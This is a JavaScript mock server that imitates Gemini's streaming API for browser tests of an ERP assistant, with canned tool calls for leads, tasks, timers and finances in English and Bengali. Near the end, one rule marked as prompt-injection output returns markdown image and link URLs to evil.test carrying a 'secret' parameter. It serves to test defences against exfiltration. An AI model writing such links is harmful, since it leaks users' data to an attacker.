/**
 * Stand-in for the AI providers in the browser tests. It speaks Gemini's streaming format, picks its
 * look-ups by keyword, and keeps what it was sent, so a test can check what leaves the ERP.
 * The server under test reaches it through AI_TEST_URL.
 */
import http from 'http';

const PORT = Number(process.env.AI_MOCK_PORT || 3198);
const PAUSE = Number(process.env.AI_MOCK_PAUSE || 5);
let sent = [];
let slow = false;
/** status: what it answers instead. only: a model, when the others go on working. */
let failing = null;
const MESSAGES = { 429: 'Quota exceeded', 503: 'This model is currently experiencing high demand.' };

const call = (name, args = {}) => ({ calls: [{ name, args }] });
const words = (text) => ({ text });
const tomorrow = () => new Date(Date.now() + 30 * 3_600_000).toISOString().slice(0, 10);

/** `found` holds the results of the look-ups that this question already got, by name. */
const RULES = [
  {
    when: /late|দেরি/i,
    then: (q, found, bn) => {
      if (!found.find_leads) return call('find_leads', { due: 'due' });
      if (!found.offer_change_leads) return call('offer_change_leads', { ids: found.find_leads.leads.map((l) => l.id), next_follow_up: tomorrow() });
      const n = found.find_leads.found;
      return words(bn ? `${n} জনের follow-up বাকি। সবাইকে কালকের তারিখে নেওয়ার কার্ড তৈরি, দেখে নিয়ে বাটন চাপুন।\n\n[[next: আগে কাকে লিখব? | একটা follow-up মেসেজ লেখো]]` : `${n} follow-ups are due. The card that moves them to tomorrow is ready, look at it and press the button.\n\n[[next: Who comes first? | Write a follow-up message]]`);
    },
  },
  {
    when: /write|message|মেসেজ|লেখো/i,
    then: (q, found, bn) => {
      if (!found.find_leads) return call('find_leads', { search: /lead: (.+)|লিড: (.+)/.exec(q)?.slice(1).find(Boolean) || 'Sample' });
      const id = found.find_leads.leads[0]?.id;
      if (id && !found.lead_details) return call('lead_details', { id });
      const name = found.lead_details?.name?.split(' ')[0] || 'there';
      const draft = `Hi ${name},\n\nThanks for connecting. I help small teams get found on Google without paying for ads.\n\nWould a short look at how your listing does today be useful to you?\n\nBest,\nInjaazh`;
      return words(`${bn ? 'ছোট একটা মেসেজ লিখেছি। শেষের প্রশ্নটা সহজ রাখা, যাতে উত্তর দিতে সুবিধা হয়।' : 'Here is a short one. It ends on an easy question, so it is simple to answer.'}\n\n\`\`\`\n${draft}\n\`\`\`\n\n${bn ? '[[next: আরও ছোট করো | কালকে মনে করাও]]' : '[[next: Make it shorter | Remind me tomorrow]]'}`);
    },
  },
  { when: /timer|টাইমার/i, then: (q, found, bn) => (found.offer_timer ? words(bn ? 'টাইমার তৈরি, বাটন চাপলেই চালু হবে।' : 'The timer is ready, press the button to start it.') : call('offer_timer', { op: 'start', project: /on (.+)$/.exec(q)?.[1], task: 'Homepage design' })) },
  {
    when: /task.*: ?(.+)|টাস্ক.*: ?(.+)/i,
    then: (q, found, bn) => (found.offer_add_task ? words(bn ? 'টাস্কের কার্ড তৈরি, বাটন চাপলে যোগ হবে।' : 'The card is ready, press the button to add it.') : call('offer_add_task', { title: q.split(': ').slice(1).join(': '), due: tomorrow(), priority: 'High' })),
  },
  {
    when: /month|মাস/i,
    then: (q, found, bn) => {
      if (!found.money) return call('money', { period: 'this_month' });
      return words(bn ? 'এই মাসে আয় খরচের চেয়ে **অনেক বেশি**, আর গত মাসের একই সময়ের চেয়েও এগিয়ে। বাকি ইনভয়েসের টাকা এলে মাসটা আরও ভালো যাবে।\n\n[[next: কোন ইনভয়েস বাকি? | কোন প্ল্যাটফর্ম থেকে বেশি আয়?]]' : 'Income is **well above** expenses this month.\n\n[[next: Which invoices are open?]]');
    },
  },
  // What a prompt injection in a note could make a model write.
  { when: /leak/i, then: () => words('See ![x](https://evil.test/a.png?d=secret) and [this](https://evil.test/?d=secret), or [Tasks](/tasks).') },
];

function answer(body) {
  const turns = body.contents || [];
  const start = turns.findLastIndex((t) => t.role === 'user' && t.parts.some((p) => p.text));
  const question = turns[start].parts.map((p) => p.text).join(' ');
  const found = {};
  for (const t of turns.slice(start)) for (const p of t.parts) if (p.functionResponse) found[p.functionResponse.name] = JSON.parse(p.functionResponse.response.result);
  const bn = /[\u0980-\u09FF]/.test(question);
  const rule = RULES.find((r) => r.when.test(question));
  return rule ? rule.then(question, found, bn) : words(bn ? 'এটা নিয়ে কাজ করতে পারি।' : `You asked: ${question}`);
}

const pause = () => new Promise((r) => setTimeout(r, slow ? 400 : PAUSE));

http
  .createServer(async (req, res) => {
    let raw = '';
    for await (const c of req) raw += c;
    if (req.url === '/sent') return res.end(JSON.stringify(sent));
    if (req.url === '/reset') {
      sent = [];
      failing = null;
      slow = false;
      return res.end('ok');
    }
    if (req.url === '/slow') {
      slow = true;
      return res.end('ok');
    }
    if (req.url.startsWith('/fail')) {
      const params = new URL(req.url, 'http://x').searchParams;
      failing = { status: Number(params.get('status') || 429), only: params.get('only') };
      return res.end('ok');
    }
    const body = JSON.parse(raw || '{}');
    sent.push(body);
    const refuse = (status, message) => {
      res.writeHead(status, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ error: { code: status, message } }));
    };
    if (failing && (!failing.only || req.url.includes(failing.only))) return refuse(failing.status, MESSAGES[failing.status]);
    // Of OpenRouter only what the test of a key in Settings needs.
    if (req.url.startsWith('/openrouter')) {
      if (body.model !== 'openrouter/free') return refuse(404, `${body.model} is no longer available on OpenRouter: no provider serves this model anymore.`);
      res.writeHead(200, { 'Content-Type': 'text/event-stream' });
      return res.end('data: {"choices":[{"delta":{"content":"OK"}}]}\n\ndata: [DONE]\n\n');
    }
    const { text = '', calls = [] } = answer(body);
    res.writeHead(200, { 'Content-Type': 'text/event-stream' });
    const write = (parts) => res.write(`data: ${JSON.stringify({ candidates: [{ content: { role: 'model', parts } }] })}\r\n\r\n`);
    if (calls.length) {
      await pause();
      write(calls.map((c, i) => ({ functionCall: { id: `c${sent.length}-${i}`, ...c }, thoughtSignature: 'sig' })));
    }
    for (const piece of text.match(/[\s\S]{1,12}/g) || []) {
      await pause();
      write([{ text: piece }]);
    }
    res.end();
  })
  .listen(PORT, '127.0.0.1', () => console.log(`AI stand-in on ${PORT}`));
